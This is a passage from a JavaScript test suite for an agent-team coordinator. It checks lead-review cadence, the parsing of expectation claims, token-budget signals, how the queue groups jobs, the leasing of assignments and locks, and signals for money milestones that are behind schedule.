    { at: at(110), run_id: 'shift-s1@2307', routine: 'shift', who: 'dev s1', item: 'money queue check', did: 'Advanced: none, every money row waits', result: 'no-change' },
    { at: at(52), run_id: 'shift-s1@0037', routine: 'shift', who: 'ops s1', item: 'money queue check', did: 'Advanced: none, every money row waits', result: 'no-change' },
  ];
  const leaks = Ld.gateLeaks({ prechecks: pre, runs, nowMs: now });
  const sig = Ld.signals({ runs, prechecks: pre, high: [], assignments: [] }, now).find((s) => s.kind === 'GATE');
  const one = Ld.signals({ runs: runs.slice(0, 1), prechecks: pre.slice(0, 1), high: [], assignments: [] }, now).find((s) => s.kind === 'GATE');
  ok('lead gateLeaks: a slot-only GO whose shift run moved nothing is the gate\'s miss; an event job (redo) and an old GO line without a why are not; two misses of one kind in 24 h are a GATE signal, one is not',
    leaks.length === 2 && leaks.every((x) => x.kind === 'high-row') && sig?.key === 'gate:high-row' && /said GO on "high row T-397" 2 times/.test(sig.evidence) && !one, JSON.stringify([leaks, sig, one]).slice(0, 400));

  const redo = [
    { op: 'open', id: 'R-20261122-9', to: 'shift', found: 'no smoke scenario', at: at(5 * 24 * 60) }, { op: 'escalate', id: 'R-20261122-9', at: at(5 * 24 * 60) },
    { op: 'open', id: 'R-20261123-5', to: 'shift', found: 'EXPECT E4', at: at(4 * 24 * 60) }, { op: 'escalate', id: 'R-20261123-5', at: at(4 * 24 * 60) },
    { op: 'open', id: 'R-20261124-1', to: 'shift', found: 'EXPECT E2', at: at(3 * 24 * 60) }, { op: 'escalate', id: 'R-20261124-1', at: at(3 * 24 * 60) },
    { op: 'open', id: 'R-20261128-9', to: 'shift', found: 'fresh', at: at(60) }, { op: 'escalate', id: 'R-20261128-9', at: at(60) },
  ];
  const first = Ld.orphans({ redo, items: [], nowMs: now });
  const full = Ld.orphans({ redo, items: first.map((o, i) => ({ id: `A-${i}`, status: 'open', item: o.item, brief: o.brief })), nowMs: now });
  const after = Ld.orphans({ redo, items: [{ id: 'A-0', status: 'done', item: 'R-20261122-9', brief: '' }, { id: 'A-1', status: 'dropped', item: 'R-20261123-5', brief: '' }], nowMs: now });
  ok('lead orphans: escalated redo items older than 12 h with no assignment become at most 2 open shift assignments, oldest first; a fresh one waits; an item adopted once is never adopted again (the lead decides it)',
    first.map((o) => o.item).join() === 'R-20261122-9,R-20261123-5' && /redo close R-20261122-9/.test(first[0].brief) && full.length === 0 && after.map((o) => o.item).join() === 'R-20261124-1'
    && Ld.duplicateOf([{ status: 'open', item: 'R-20261122-9', brief: '' }], 'R-20261122-9') !== null, JSON.stringify([first.map((o) => o.item), full, after.map((o) => o.item)]));

  const Co = await import(join(Q, 'coordinator.mjs'));
  const ls = (x) => Co.liveSync({ branch: 'dev/x', dirty: false, tip: 'a', head: 'b', onMain: true, firstParent: false, ...x });
  ok('coordinator liveSync: a merged PR branch goes back to main, main behind fast-forwards; tracked changes, an unmerged tip, a fresh branch cut from main or a checkout already at origin/main stay',
    ls({}) === 'checkout-main' && ls({ branch: 'main', firstParent: true }) === 'ff' && ls({ dirty: true }) === 'stay' && ls({ onMain: false }) === 'stay' && ls({ firstParent: true }) === 'stay' && ls({ branch: 'main', tip: 'b' }) === 'stay'
    && /liveSync\(s\)/.test(readFileSync(join(Q, 'coordinator.mjs'), 'utf8')), [ls({}), ls({ branch: 'main', firstParent: true })].join());
}

// ---- the lead reviews every 2 h while not steady, still over 3 h windows (the owner 2026-11-29) ----
{
  const Ld = await import(join(Q, 'lead.mjs'));
  const now = Date.parse('2026-11-29T08:00:00Z'); const seen = (min) => ({ hash: Ld.signalHash([]), keys: [], at: now - min * 6e4 });
  const t121 = Ld.leadTrigger({ signals: [], last: seen(121), runsSince: 1, nowMs: now, tight: true }); const t110 = Ld.leadTrigger({ signals: [], last: seen(110), runsSince: 3, nowMs: now, tight: true });
  const sg = [{ kind: 'MISS', key: 'miss:x' }]; const tSig = Ld.leadTrigger({ signals: sg, last: { hash: Ld.signalHash(sg), keys: ['miss:x'], at: now - 125 * 6e4 }, runsSince: 1, nowMs: now, tight: true });
  ok('lead cadence: while not steady a review is owed 2 h after the last lead job (not 3), a stuck signal no longer holds it back past 2 h, never inside 2 h; the brief still compares 3 h windows',
    Ld.REVIEW_EVERY_H === 2 && Ld.LEAD_GAP_MIN === 120 && Ld.REVIEW_H === 3 && t121.fire && !t110.fire && tSig.fire, JSON.stringify([t121, t110, tSig]));
}

// a money signal key carries '+' (money:M1:human_visits_30d+studio_requests): its gone claim must parse, else the lead is flagged for no Expect line (2026-12-03, lead@2026-12-03T0448)
{
  const Ld = await import(join(Q, 'lead.mjs'));
  const now = Date.parse('2026-12-03T08:00:00Z'); const at = new Date(now - 2 * 36e5).toISOString();
  const r = { at, run_id: 'lead@0600', routine: 'lead', who: 'lead', item: 'x', did: 'did: y · Advanced: E11 · Expect: gone money:M1:human_visits_30d+studio_requests @+168h · Detector: none, z' };
  const ps = Ld.predictions([r]);
  ok('lead Expect: a gone key with + parses whole (money signals), so the session is not a LEAD signal',
    ps.length === 1 && ps[0].key === 'money:M1:human_visits_30d+studio_requests' && Ld.vagueLeads([r], '2026-12-01').length === 0, JSON.stringify(ps));
}

// ---- the lead's claims are judged by the machine; a lead session with no claim or no detector is a signal (the owner 2026-11-29) ----
{
  const Ld = await import(join(Q, 'lead.mjs'));
  const now = Date.parse('2026-11-29T08:00:00Z'); const at = (h) => new Date(now - h * 36e5).toISOString();
  const shift = (h, noop) => ({ at: at(h), run_id: `shift@${h}`, routine: 'shift', who: 'dev s1', item: 'x', did: noop ? 'Advanced: none, waits' : 'merged · Advanced: E8', links: noop ? [] : ['https://github.com/your-org/ops/pull/1'], result: noop ? 'no-change' : 'done', tokens: { in: 100000, cached: 0, out: 0 } });
  const lead = { at: at(7), run_id: 'lead@0100', routine: 'lead', who: 'lead', item: 'slot gate', did: 'did: held rows · Expect: noop<=20% @+6h · Expect: gone blocker:T-397 @+6h · Expect: permoved<=50k @+12h · Detector: https://github.com/your-org/ops/pull/1505' };
  const runs = [lead, shift(6, true), shift(5, true), shift(4, false), shift(3, false)];
  const ps = Ld.predictions(runs); const js = Ld.judged({ runs, sigs: [{ key: 'blocker:T-397' }], nowMs: now });
  const refOnly = { at: at(1), run_id: 'lead@0700', routine: 'lead', who: 'lead', item: 'x', did: 'did: y · Expect: gone cost:lead @+6h · Detector: #1659 · Advanced: E13' };
  ok('lead signals: a Detector line naming the PR as repo#N (lead.md says `Detector: <PR>`) counts like a URL; lead@2026-12-02T1850 wrote #1659 and got a false LEAD signal',
    !Ld.signals({ runs: [refOnly], high: [], assignments: [] }, now).some((s) => s.kind === 'LEAD'), JSON.stringify(Ld.vagueLeads([refOnly], at(5))));

  ok('lead predictions: Expect lines parse to noop, gone and permoved claims; due ones are judged on the shift runs between claim and due time (50% > 20% is a MISS), a signal still there fails gone, one not yet due waits',
    ps.length === 3 && js.length === 2 && js.find((x) => x.kind === 'noop')?.pass === false && /50% of 4 runs/.test(js.find((x) => x.kind === 'noop').actual) && js.find((x) => x.kind === 'gone')?.pass === false
    && Ld.judged({ runs: [lead, shift(5, false)], sigs: [], nowMs: now }).every((x) => x.pass), JSON.stringify(js).slice(0, 400));
  const vague = { at: at(2), run_id: 'lead@0600', routine: 'lead', who: 'lead', item: 'x', did: 'found: y · did: z · Advanced: E11' };
  const sg = Ld.signals({ runs: [...runs, vague, { ...vague, run_id: 'lead@0600#2', did: 'Expect: noop<=10% @+4h' }, { at: at(30), run_id: 'lead@old', routine: 'lead', who: 'lead', did: 'no lines' }], high: [], assignments: [] }, now);
  ok('lead signals: a due claim that failed is a MISS for the next review; a lead session (its #n reports together) with no Expect or no Detector line is a LEAD signal; a session with both, or one before the rule, is not',
    sg.some((s) => s.kind === 'MISS' && /noop<=20%/.test(s.key)) && sg.filter((s) => s.kind === 'LEAD').map((s) => s.key).join() === 'lead:lead@0600' && /without a Detector line/.test(sg.find((s) => s.kind === 'LEAD').evidence)
    && /Your claims, judged by the machine:\n- MISS lead@0100 "Expect: noop<=20% @\+6h"/.test(Ld.reviewText(runs, [{ key: 'blocker:T-397' }], now).join('\n')), sg.map((s) => s.key).join(' | '));
}

// the coordinator runs from its own runtime clone on origin/main; sessions still start in the shared checkout (2026-11-29)
{
  const pr = spawnSync('bash', [join(Q, 'install-coordinator.sh'), '--print'], { encoding: 'utf8', env: { ...process.env, HQ_RUNTIME: '/rt/hq', HQ_WORKDIR: '/work/hq' } }).stdout;
  const keys = /COORDINATOR_KEYS = \[([^\]]*)\]/.exec(readFileSync(join(Q, 'protected-lib.mjs'), 'utf8'))?.[1] ?? '';
  ok('runtime clone: the plist runs coordinator.mjs from HQ_RUNTIME and passes HQ_RUNTIME + HQ_WORKDIR (allowed plist keys); tick.mjs starts sessions in HQ_WORKDIR; the piped gate falls back to HQ_RUNTIME',
    /<string>\/rt\/hq\/scripts\/quality\/coordinator\.mjs<\/string><string>--loop/.test(pr) && /<key>HQ_RUNTIME<\/key><string>\/rt\/hq<\/string>/.test(pr) && /<key>HQ_WORKDIR<\/key><string>\/work\/hq<\/string>/.test(pr)
      && /'HQ_RUNTIME'/.test(keys) && /'HQ_WORKDIR'/.test(keys) && /cwd: process\.env\.HQ_WORKDIR \|\| ROOT/.test(readFileSync(join(Q, 'tick.mjs'), 'utf8'))
      && /GATE_DIR=\$\{HQ_RUNTIME:-/.test(readFileSync(join(Q, '..', 'agent-team-gate.sh'), 'utf8')), pr.slice(0, 300));
}
// one theme per session and a token budget per routine (the owner 2026-11-29: 500k-1M a session is too much; related work together, scope narrow)
{
  const D = join(T, 'theme'); mkdirSync(D, { recursive: true });
  const r = spawnSync('node', ['--input-type=module', '-e', `const q = await import(${JSON.stringify(join(Q, 'queue.mjs'))}); const c = await import(${JSON.stringify(join(Q, 'coordinator.mjs'))});
    const a = q.enqueue({ routine: 's', reason: 'slot 07:07' }, 1); const b = q.enqueue({ routine: 's', reason: 'redo R-1 @studio', priority: 1 }, 2);
    const d = q.enqueue({ routine: 's', reason: 'redo R-2 @site', priority: 1 }, 3); const e = q.enqueue({ routine: 's', reason: 'assignment A-1 @studio' }, 4);
    const f = q.enqueue({ routine: 's', reason: 'redo R-3 @studio' }, 5); const g = q.enqueue({ routine: 's', reason: 'slot 07:37' }, 6); const h = q.enqueue({ routine: 's', reason: 'redo R-1 @studio' }, 7);
    const jobs = q.jobs('queued').map((j) => j.reason);
    console.log(JSON.stringify({ ids: [a, b, d, e, f, g, h], jobs, tag: [c.areaTag('studio#747 bot gate'), c.areaTag('sweep:/ site-header'), c.areaTag('T-256 drain')],
      budget: c.jobText({ id: 1, priority: 1, routine: 'archestack-autopilot-20m', reason: 'redo R-1 @studio' }), none: c.jobText({ id: 2, priority: 1, routine: 'x', reason: 'slot 01:00' }) }));`], { encoding: 'utf8', env: { ...process.env, HQ_DB: join(D, 'hq.db'), AGENT_TEAM_QUALITY: join(D, 'q'), AGENT_TEAM_LOCKS: join(D, 'locks') }, timeout: 60000 });
  let o; try { o = JSON.parse(r.stdout.trim().split('\n').at(-1)); } catch { o = { error: (r.stdout + r.stderr).slice(-300) }; }
  ok('queue themes: a slot joins any job; work of one area joins (at most 2 items); another area or a third item is its own job; the same reason twice merges',
    JSON.stringify(o.jobs) === JSON.stringify(['slot 07:07 + redo R-1 @studio + assignment A-1 @studio + slot 07:37', 'redo R-2 @site', 'redo R-3 @studio']) && o.ids?.[6] === o.ids?.[1], JSON.stringify(o));
  ok('coordinator areaTag + jobText: studio/site/hq themes; a routine with a budget tells its session the budget, one without does not',
    JSON.stringify(o.tag) === '["studio","site","hq"]' && /Token budget: 300k priced/.test(o.budget ?? '') && /one theme/.test(o.budget ?? '') && !/Token budget/.test(o.none ?? ''), JSON.stringify(o));
  const L = await import(join(Q, 'lead.mjs')); const now = Date.parse('2026-11-29T06:00:00Z');
  const R = (run_id, at, routine, cached, calls, who = routine) => ({ run_id, at, routine, who, item: run_id, calls, tokens: { in: 1000, cached, out: 1000 } });
  const runs = [R('shift@a', '2026-11-29T05:00:00Z', 'shift', 4e6, 80), R('shift@a#2', '2026-11-29T05:01:00Z', 'shift', 1e5, 5), R('shift@b', '2026-11-29T04:00:00Z', 'shift', 3.5e6, 60),
    R('shift@c', '2026-11-29T04:30:00Z', 'shift', 1e6, 20), R('shift@old', '2026-11-28T20:00:00Z', 'shift', 9e6, 90), R('k@1', '2026-11-29T05:00:00Z', 'owner', 9e6, 99, 'owner'), R('lead@x', '2026-11-29T05:00:00Z', 'lead', 3e6, 40)];
  const over = L.costOver(runs, now); const sig = L.signals({ runs }, now).filter((x) => x.kind === 'COST');
  ok('lead costOver/COST: a session sums its #n reports; the owner (and his interactive claude) and runs older than COST_H do not count; two shift sessions over 300k raise cost:shift, one lead session alone does not',
    JSON.stringify(over.map((x) => x.id)) === '["shift@a","shift@b","lead@x"]' && over[0].tokens === 2 * 1000 + 410000 + 10000 && sig.length === 1 && sig[0].key === 'cost:shift' && /Levers/.test(sig[0].evidence), JSON.stringify({ over, sig }));
  ok('lead steady: a COST signal keeps the team unsteady, so the periodic review keeps running while sessions are over budget', /'COST'\]\.includes\(x\.kind\)/.test(readFileSync(join(Q, 'lead.mjs'), 'utf8')) && L.steady([], sig, now).ok === false);
}
// lead costOver: an interactive session is the owner's direct ask run by hand (#1715)
{
  const L = await import(join(Q, 'lead.mjs'));
  const kenRow = { run_id: 'shift@2026-12-04T0942', at: '2026-12-04T02:42:09.744Z', routine: 'shift', who: 'dev interactive', item: 'llm-openai', calls: 49, tokens: { in: 144519, cached: 5172949, out: 29360 } };
  const nowI = Date.parse('2026-12-04T07:00:00Z');
  ok('lead costOver: an interactive session (who "dev interactive", the real 809k row of 12-04) is the owner\'s, not a shift cost; the same row as a tick shift still counts',
    L.costOver([kenRow], nowI).length === 0 && L.costOver([{ ...kenRow, who: 'shift' }], nowI).length === 1 && L.signals({ runs: [kenRow, { ...kenRow, run_id: 'shift@b' }] }, nowI).every((x) => x.kind !== 'COST'), '');
}
// ---- work-bound shifts (the owner 2026-11-29: no "fewer" empty runs; a shift starts only for named work) ----
{
  const L = await import(join(Q, 'lead.mjs')); const Cm = await import(join(Q, 'coordinator.mjs'));
  const vb = [{ id: 'V-1', verdict: 'dropped', idea: 'Sell on a freelance marketplace', why: 'the owner: Studio competes with them', keys: ['upwork', 'freelance marketplace'], reopen: 'never' }, { id: 'V-2', verdict: 'parked', idea: 'Team stack', why: 'waits on a repo', keys: ['team stack'] }];
  const vs = L.ideaSeen({ text: 'Studio packages on a marketplace for freelance work', verdicts: vb, ideas: [{ id: 'I-1', status: 'failed', title: 'Owner claim page with monthly numbers', why: 'no audience' }] });
  ok('verdict book: an idea whose words run into an earlier verdict is found (every word of a key, any order); a failed or dropped match refuses a new filing unless new evidence is named; a parked match and a near match on a failed pipeline idea are shown but never refuse; a verdict line needs its idea, verdict, evidence and keys',
    vs.length === 1 && vs[0].id === 'V-1' && vs[0].hard && /already judged/.test(L.ideaSeenRefusal({ seen: vs })) && L.ideaSeenRefusal({ seen: vs, fresh: 'a buyer wrote to us on 2027-01-05 asking for it' }) === null
    && L.ideaSeenRefusal({ seen: L.ideaSeen({ text: 'a stack for a team', verdicts: vb }) }) === null && L.ideaSeen({ text: 'a stack for a team', verdicts: vb })[0].id === 'V-2'
    && L.ideaSeen({ text: 'claim page for the owner with numbers', ideas: [{ id: 'I-1', status: 'failed', title: 'Owner claim page with monthly numbers' }] })[0]?.hard === false
    && L.ideaSeen({ text: 'a feed of weekly risers', verdicts: vb }).length === 0
    && L.verdictProblems({ idea: 'x', verdict: 'maybe', why: 'short', keys: 'ab' }).length === 3 && L.verdictProblems({ idea: 'x', verdict: 'failed', why: 'the vendor ships it in core, issue 123 closed 2026-12-01', keys: 'hermes roles' }).length === 0
    && L.readVerdicts().length >= 40 && L.readVerdicts().every((v) => v.id && L.VERDICTS.includes(v.verdict) && v.why && v.keys?.length), JSON.stringify(vs));

  const wd = L.workItems({ due: 'DUE drain 2026-12-02T03:38:00.000Z\nDUE revenue never\nDUE growth 2026-12-02T03:48:00.000Z', busy: new Set(['growth']), day: '2026-12-02' });
  ok('work-bound workItems: every due duty is offered, not only the first, and its key carries the last run, so a duty due again the same day is a new offer and a spent first duty cannot hide the rest',
    JSON.stringify(wd.map((x) => x.key)) === '["duty:drain:2026-12-02:2026-12-02T03:38:00.000Z","duty:revenue:2026-12-02:never"]'
    && Cm.workPick({ items: wd, queued: 0, seen: (k) => k === wd[0].key })[0]?.id === 'revenue'
    && L.workItems({ due: 'DUE drain 2026-12-02T07:40:00.000Z', day: '2026-12-02' })[0].key !== wd[0].key, JSON.stringify(wd));

  const bd = (reason, held = []) => L.boundDecision({ reason, held: new Set(held) }).go;
  ok('work-bound: an event job starts only for work it names; a clock slot or a held id names none, and no count of other open work turns that into GO',
    !bd('slot 10:07') && !bd('slot 10:07 + slot 10:37') && !bd('redo R-20261129-11', ['R-20261129-11']) && !bd('slot 10:07 + row T-1', ['T-1'])
    && bd('slot 10:07 + redo R-1') && bd('inbox: a new line from the owner @owner') && bd('row T-1 + row T-2', ['T-1']) && bd('duty sweep @site'));
  const tasks = '- [ ] **T-1** · build the thing\n- [ ] **T-2** · other\n- [ ] **T-3** · waits';
  const hi = [{ kind: 'HIGH', id: 'T-1', title: 'build' }, { kind: 'HIGH', id: 'T-2', title: 'other' }, { kind: 'BLOCKED', id: 'T-4' }, { kind: 'HIGH', id: 'T-3' }, { kind: 'HIGH', id: 'T-5' }];
  const w = L.workItems({ due: 'DUE sweep\nplaybook…', high: hi, tasks, held: new Set(['T-2']), waiting: ['T-3'], busy: new Set(['T-5']), day: '2026-11-29' });
  const w2 = L.workItems({ high: hi.slice(0, 1), tasks: tasks.replace('build the thing', 'build the thing · wait on: the owner') });
  ok('work-bound workItems: the due duty (keyed by its day) then movable HIGH rows; held, waiting, queued and non-HIGH rows are not offered; a row\'s key changes only when its TASKS.md line changes',
    JSON.stringify(w.map((x) => x.reason)) === '["duty sweep","row T-1"]' && w[0].key === 'duty:sweep:2026-11-29' && /^row:T-1:[0-9a-f]{10}$/.test(w[1].key) && w2[0].key !== w[1].key
    && L.workItems({ high: hi.slice(0, 1), tasks })[0].key === w[1].key && L.workItems({ due: 'NONE' }).length === 0, JSON.stringify([w, w2]));
  const marked = []; const seen = (k) => { marked.push(k); return k === 'a'; };
  const items = [{ key: 'a' }, { key: 'b' }, { key: 'c' }];
  ok('work-bound workPick: nothing while a shift job is queued; an offered key is never offered again; only `room` items are taken and only those keys are recorded',
    Cm.workPick({ items, queued: 1, seen }).length === 0 && marked.length === 0 && JSON.stringify(Cm.workPick({ items, queued: 0, seen }).map((x) => x.key)) === '["b"]' && JSON.stringify(marked) === '["a","b"]', JSON.stringify(marked));
  const csrc = readFileSync(join(Q, 'coordinator.mjs'), 'utf8'); const gsrc = readFileSync(join(ROOT, 'scripts/agent-team-gate.sh'), 'utf8');
  const jt = Cm.jobText({ id: 3, priority: 2, routine: 'archestack-autopilot-20m', reason: 'row T-1 @hq' });
  ok('work-bound wiring: a shift clock slot owes no job; workEvents runs every tick; the shift prompt names its item and forbids picking more; the gate fails closed on no answer',
    /plan\.slot && r\.id === SHIFT\) log/.test(csrc) && /step\('work', \(\) => workEvents\(nowMs\)\)/.test(csrc) && /Your work is exactly this job's item\(s\): row T-1 @hq/.test(jt) && /take nothing else/.test(jt)
    && !/Your work is exactly/.test(Cm.jobText({ id: 4, priority: 2, routine: 'archestack-autopilot-20m', reason: 'slot 10:07' })) && /\*\) act="IDLE the work check gave no answer/.test(gsrc), jt);
  const now = Date.parse('2026-11-29T12:00:00Z'); const sj = (started_at, reason = 'row T-1') => ({ routine: 'archestack-autopilot-20m', reason, started_at, ended_at: started_at, note: '' });
  const em = (st) => L.signals(st, now).some((x) => x.key === 'empty-queue');
  ok('work-bound EMPTY: no shift job queued or running and none started in emptyH with no open assignment asks the lead to fill the queue; a recent start, an active shift job, an open assignment or a state without the active list does not',
    em({ active: [], jobs: [sj('2026-11-29T10:00:00Z')] }) && !em({ active: [], jobs: [sj('2026-11-29T11:30:00Z')] }) && !em({ active: [sj('2026-11-29T11:59:00Z')], jobs: [] })
    && !em({ active: [], jobs: [], assignments: [{ id: 'A-1', to: 'shift', status: 'open', priority: 1 }] }) && !em({ jobs: [] }) && em({ active: [sj('2026-11-29T11:59:00Z', 'qa #1')], jobs: [] }));
}

// ---- no luck left in the start path (the owner 2026-11-29: "find where luck is still left") ----
{
  const D = join(realpathSync(T), 'noluck'); mkdirSync(join(D, 'q/lead'), { recursive: true });
  const r = spawnSync('node', ['--input-type=module', '-e', `const c = await import(${JSON.stringify(join(Q, 'coordinator.mjs'))}); const h = await import(${JSON.stringify(join(Q, 'hqdb.mjs'))}); const L = await import(${JSON.stringify(join(Q, 'lead.mjs'))});
    const keys = c.workKeys('assignment A-20261129-3 @hq + redo-severe R-20261129-9 @site + row T-7 @hq + duty sweep @site + inbox: a new line from the owner @owner + slot 10:07');
    const f1 = h.firstTime('work:row:T-7:abc'); const f2 = h.firstTime('work:row:T-7:abc'); const gone = h.forget('work:row:T-7:'); const f3 = h.firstTime('work:row:T-7:abc'); const other = h.firstTime('work:row:T-70:x'); const g2 = h.forget('work:row:T-7:');
    L.assignAdd({ to: 'shift', item: 'T-1', brief: 'a; done when x; earns y', priority: 0 }); L.assignAdd({ to: 'shift', item: 'T-2', brief: 'b; done when x; earns y', priority: 1 }); L.assignAdd({ to: 'shift', item: 'T-3', brief: 'c; done when x; earns y', priority: 2 });
    const ids = L.assignments().map((x) => x.id);
    const none = L.assignTakeIds({ slot: 1, job: 'row T-9 @hq' }); const mine = L.assignTakeIds({ slot: 2, job: 'assignment ' + ids[2] + ' @hq' }); const again = L.assignTakeIds({ slot: 3, job: 'assignment ' + ids[2] + ' @hq' });
    console.log(JSON.stringify({ keys, f: [f1, f2, gone, f3, other, g2], none: none.length, mine: mine.map((x) => x.id), want: ids[2], again: again.length, open: L.openAssignments(L.assignments(), 'shift').map((x) => x.id), first: ids[0] }));`],
  { encoding: 'utf8', env: { ...env, HQ_DB: join(D, 'hq.db'), AGENT_TEAM_QUALITY: join(D, 'q') } });
  let o; try { o = JSON.parse(r.stdout.trim().split('\n').at(-1)); } catch { o = { error: (r.stdout + r.stderr).slice(-400) }; }
  ok('no luck: a job\'s offer keys come from its reasons (assignment, redo any round, row any version, duty any day; inbox and slot use none); forget() puts exactly that prefix back on offer',
    JSON.stringify(o.keys) === '["assign:A-20261129-3","redo:R-20261129-9:","work:row:T-7:","work:duty:sweep:"]' && JSON.stringify(o.f) === '[true,false,1,true,true,1]', JSON.stringify(o));
  ok('no luck: a job takes exactly the assignments it names, by id, once; a job naming none takes none, even with more urgent ones open',
    o.none === 0 && JSON.stringify(o.mine) === JSON.stringify([o.want]) && o.again === 0 && o.open?.[0] === o.first && !o.open.includes(o.want), JSON.stringify(o));
  const csrc = readFileSync(join(Q, 'coordinator.mjs'), 'utf8'); const gsrc = readFileSync(join(ROOT, 'scripts/agent-team-gate.sh'), 'utf8'); const lsrc = readFileSync(join(Q, 'lead.mjs'), 'utf8');
  ok('no luck wiring: a killed/lost job or a tick with no answer releases its work; one producer per assignment (keyed by its last take); the gate takes the job\'s own assignments and no duty, high row or role scan for a named job; the duty and high readers fail closed',
    /!== 'done'\) release\(j/.test(csrc) && /if \(!gated\) release\(j/.test(csrc) && !/flowNext\(/.test(csrc) && /assign:\$\{x\.id\}\$\{x\.takenAt/.test(csrc)
    && /assign take --slot "\$n" --job "\$HQ_JOB_REASON"/.test(gsrc) && /\*\) echo "== duty \(2a\): not this job's"/.test(gsrc) && /scan="SKIP this job names its work"/.test(gsrc)
    && /agent-team-due failed/.test(lsrc) && /no session \(fail closed\)/.test(lsrc));
  ok('no luck outcome: a report\'s structured result decides moved/no-op; the words "skipped" or "no change" in its prose do not override result: done',
    (await import(join(Q, 'lead.mjs'))).outcome({ did: 'found: x · did: skipped the old path, shipped the new one · Advanced: E2', result: 'done' }).outcome === 'moved' && (await import(join(Q, 'lead.mjs'))).outcome({ did: 'did: skipped', result: 'no-change' }).outcome === 'noop' && (await import(join(Q, 'lead.mjs'))).outcome({ did: 'did: skipped' }).outcome === 'noop');
}

// ---- a claim lives as long as its job (the owner 2026-11-29: no 6-hour clock) ----
{
  const D = join(realpathSync(T), 'lease'); const LK = join(D, 'locks'); mkdirSync(join(D, 'q/lead'), { recursive: true }); mkdirSync(LK, { recursive: true });
  const genv = { ...env, AGENT_TEAM_LOCKS: LK, AGENT_TEAM_QUALITY: join(D, 'q'), HQ_DB: join(D, 'hq.db'), GATE_TEST: '1' };
  const gate = (extra, ...a) => spawnSync('bash', [join(ROOT, 'scripts/agent-team-gate.sh'), ...a], { encoding: 'utf8', env: { ...genv, ...extra } }).stdout.trim();
  const c1 = gate({ ARCHESTACK_JOB: '41' }, 'claim', 'T-1', 'job claim'); const owner = readFileSync(join(LK, 'claim-T-1/job'), 'utf8').trim();
  const c2 = gate({}, 'claim', 'T-2', 'hand claim');
  const old = new Date(Date.now() - 7 * 3600e3); for (const k of ['claim-T-1', 'claim-T-2']) utimesSync(join(LK, k), old, old);
  const again1 = gate({}, 'claim', 'T-1'); const again2 = gate({}, 'claim', 'T-2');
  const r = spawnSync('node', ['--input-type=module', '-e', `const c = await import(${JSON.stringify(join(Q, 'coordinator.mjs'))}); const L = await import(${JSON.stringify(join(Q, 'lead.mjs'))});
    const gone = c.releaseLocks(41, ${JSON.stringify(LK)}); const other = c.releaseLocks(99, ${JSON.stringify(LK)});
    L.assignAdd({ to: 'shift', item: 'T-5', brief: 'a; done when x; earns y', priority: 0 }); L.assignAdd({ to: 'shift', item: 'T-6', brief: 'b; done when x; earns y', priority: 0 });
    const [a, b] = L.assignments().map((x) => x.id);
    process.env.ARCHESTACK_JOB = '7'; L.assignTakeIds({ slot: 1, job: 'assignment ' + a + ' + assignment ' + b });
    const st0 = L.foldAssignments((await import('node:fs')).readFileSync(${JSON.stringify(join(D, 'q/lead/assignments.jsonl'))}, 'utf8').trim().split('\\n').map((l) => JSON.parse(l)), Date.now() + 9 * 3600e3).map((x) => x.status);
    const died = L.assignEndJob(7, true); const st1 = L.assignments().map((x) => x.status + (x.retaken ? '*' : ''));
    process.env.ARCHESTACK_JOB = '8'; L.assignTakeIds({ slot: 2, job: 'assignment ' + a }); const ended = L.assignEndJob(8, false);
    process.env.ARCHESTACK_JOB = '9'; L.assignTakeIds({ slot: 3, job: 'assignment ' + b }); L.assignEndJob(9, true);
    console.log(JSON.stringify({ gone, other, st0, died, st1, ended, final: L.assignments().map((x) => x.status + ':' + (x.why ?? '')) }));`],
    { encoding: 'utf8', env: genv });
  let o; try { o = JSON.parse(r.stdout.trim().split('\n').at(-1)); } catch { o = { error: (r.stdout + r.stderr).slice(-400) }; }
  ok('lease: a claim made inside a coordinator job records the job and does not expire by age (7 h old, still TAKEN); a hand claim still expires after 6 h',
    /^CLAIMED T-1/.test(c1) && owner === '41' && /^CLAIMED T-2/.test(c2) && /^TAKEN T-1/.test(again1) && /^CLAIMED T-2/.test(again2), [c1, owner, c2, again1, again2].join(' | '));
  ok('lease: the coordinator removes exactly the locks a finished job owns, at once',
    JSON.stringify(o.gone) === '["claim-T-1"]' && JSON.stringify(o.other) === '[]', JSON.stringify(o));
  ok('lease: an assignment taken by a job stays taken past takenH; the job dying opens it again once, a second death drops it; a job ending without done/drop drops it with that reason',
    JSON.stringify(o.st0) === '["taken","taken"]' && o.died?.length === 2 && JSON.stringify(o.st1) === '["open*","open*"]' && o.ended?.[0]?.op === 'drop'
    && /^dropped:job #8 ended without assign done or drop/.test(o.final?.[0] ?? '') && /^dropped:two sessions died on it/.test(o.final?.[1] ?? ''), JSON.stringify(o));
  const csrc = readFileSync(join(Q, 'coordinator.mjs'), 'utf8');
  ok('lease wiring: every finished job (not a limit death, which comes back as the same job) settles its locks and assignments', /if \(!lim\) endJob\(j, /.test(csrc));
}

// ---- the MONEY signal (the owner 2026-11-29): a money-plan milestone that falls behind is the lead's to pull in ----
{
  const L = await import(join(Q, 'lead.mjs')); const now = Date.parse('2026-11-29T12:00:00Z');
  const ms = (status, needs, id = 'M3') => ({ id, name: 'GitHub fund', date: '2027-03-31', status, projected: '2027-09-15', money: { per: 'once', low: 0, high: 10000 }, needs });
  const fresh = { at: now - 3600e3, milestones: [ms('behind', [{ metric: 'stars', value: 100, actual: 16, state: 'behind' }, { metric: 'npm', value: 1000, actual: 349, state: 'on-track' }]), ms('on-track', [], 'M2'), ms('done', [], 'M1')] };
  const a = L.moneySignals(fresh, now); const b = L.moneySignals({ ...fresh, milestones: [ms('behind', [{ metric: 'stars', value: 100, actual: 16, state: 'behind' }, { metric: 'npm', value: 1000, actual: 349, state: 'behind' }])] }, now);
  const stale = L.moneySignals({ ...fresh, at: now - 30 * 3600e3 }, now);
  const viaSignals = L.signals({ money: fresh }, now).filter((x) => x.kind === 'MONEY');
  ok('MONEY: one signal per behind milestone, keyed by its id and the metrics that hold it (same state = same key, a new blocker = a new key); on-track and done raise none; a snapshot older than 24 h is money:stale; no snapshot raises nothing; it is not part of steady()',
    a.length === 1 && a[0].key === 'money:M3:stars' && /M3 GitHub fund \(due 2027-03-31, \$0-10000 once\) is behind: stars 16 of 100; at today's rates 2027-09-15/.test(a[0].evidence)
    && b[0].key === 'money:M3:npm+stars' && stale.some((x) => x.key === 'money:stale') && L.moneySignals(null, now).length === 0
    && viaSignals.length === 1 && JSON.stringify(L.steady([], viaSignals, now)) === JSON.stringify(L.steady([], [], now)), JSON.stringify([a, b, stale]));
}

// ---- the lead assigns work for a money milestone that is behind (the owner 2026-11-29) ----
{
